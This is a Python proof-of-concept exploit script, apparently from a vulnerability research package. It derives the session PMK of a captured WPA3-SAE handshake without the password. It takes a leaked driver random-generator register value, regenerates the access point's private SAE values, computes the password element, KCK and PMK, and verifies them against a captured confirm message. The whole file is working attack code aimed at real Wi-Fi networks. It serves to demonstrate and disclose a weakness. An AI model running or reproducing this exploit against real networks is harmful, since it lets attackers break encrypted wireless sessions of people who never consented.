#!/usr/bin/env python3
"""Offline check: derive the PMK of a captured WPA3-SAE login without the password.

Inputs: a monitor-mode capture of ONE complete SAE exchange between a real client and the access point, and the value
of the driver's RandomByte register just BEFORE that exchange (read from the access point's memory with root access,
or found by sae_state_search.py). The script steps the generator forward from that value, takes the access point's two private SAE
values (rand, mask) from its output, and from them computes the password element, the shared secret, KCK and PMK.
It proves the result by recomputing an SAE confirm value found in the capture.

It does not search for the register value and does not recover the password. Group 19 only.
usage: sae_pmk_from_capture.py <register-before-hex> <capture.pcap> <bssid>
"""
import hashlib, hmac, os, struct, sys
_here = os.path.dirname(os.path.abspath(__file__)); sys.path.insert(0, _here)
from mtkpoc import p256 as E, crypto as C, sae as V


def main():
    if len(sys.argv) != 4: sys.exit(__doc__)
    before = int(sys.argv[1], 0); bssid = V.mac(sys.argv[3]); fr = []
    for link, p in V.pcap_frames(sys.argv[2]):
        if link == 127: p = p[struct.unpack('<H', p[2:4])[0]:]
        if p[0] == 0xb0 and len(p) >= 30 and not (p[1] & 0x40):
            alg, seq, st = struct.unpack('<HHH', p[24:30])
            if alg == 3: fr.append((p[10:16], seq, st, p[30:]))
    apc = [f for f in fr if f[0] == bssid and f[1] == 1][-1]; stc = [f for f in fr if f[0] != bssid and f[1] == 1][-1]
    st_conf = [f for f in fr if f[0] != bssid and f[1] == 2]; ap_conf = [f for f in fr if f[0] == bssid and f[1] == 2]
    use_ap = not st_conf                                   # if the capture missed the station's confirm, check the AP's (same KCK)
    conf = (ap_conf if use_ap else st_conf)[-1]
    sc_ap, el_ap = int.from_bytes(apc[3][2:34], 'big'), E.eparse(apc[3][34:98])
    sc_st, el_st = int.from_bytes(stc[3][2:34], 'big'), E.eparse(stc[3][34:98])
    stream = V.stream_from(before, 64); stream = stream[0] if isinstance(stream, tuple) else stream
    rand, mask = int.from_bytes(stream[:32], 'big'), int.from_bytes(stream[32:64], 'big')
    print('AP commit scalar equals (rand + mask) mod r from the generator output:', (rand + mask) % E.R == sc_ap)
    pwe = E.pneg(E.pmul(pow(mask, -1, E.R), el_ap))
    print('password element recovered and on the curve:', E.on_curve(pwe))
    k = E.pmul(rand, E.padd(E.pmul(sc_st, pwe), el_st))[0].to_bytes(32, 'big')
    ctx = ((sc_ap + sc_st) % E.R).to_bytes(32, 'big')
    kp = C.kdf_sha256(hmac.new(bytes(32), k, hashlib.sha256).digest(), b'SAE KCK and PMK', ctx, 512); kck, pmk = kp[:32], kp[32:]
    order = (apc[3][2:98] + stc[3][2:98]) if use_ap else (stc[3][2:98] + apc[3][2:98])
    mine = hmac.new(kck, conf[3][:2] + order, hashlib.sha256).digest()
    print('%s confirm in the capture: %s' % ('access point' if use_ap else 'station', conf[3][2:34].hex()))
    print('confirm computed offline      : %s' % mine.hex())
    ok = mine == conf[3][2:34]
    print('RESULT:', 'MATCH - the session PMK was derived without the password' if ok else 'no match')
    if ok: print('sha256(PMK) = %s   PMKID = %s' % (hashlib.sha256(pmk).hexdigest(), ctx[:16].hex()))


if __name__ == '__main__':
    main()
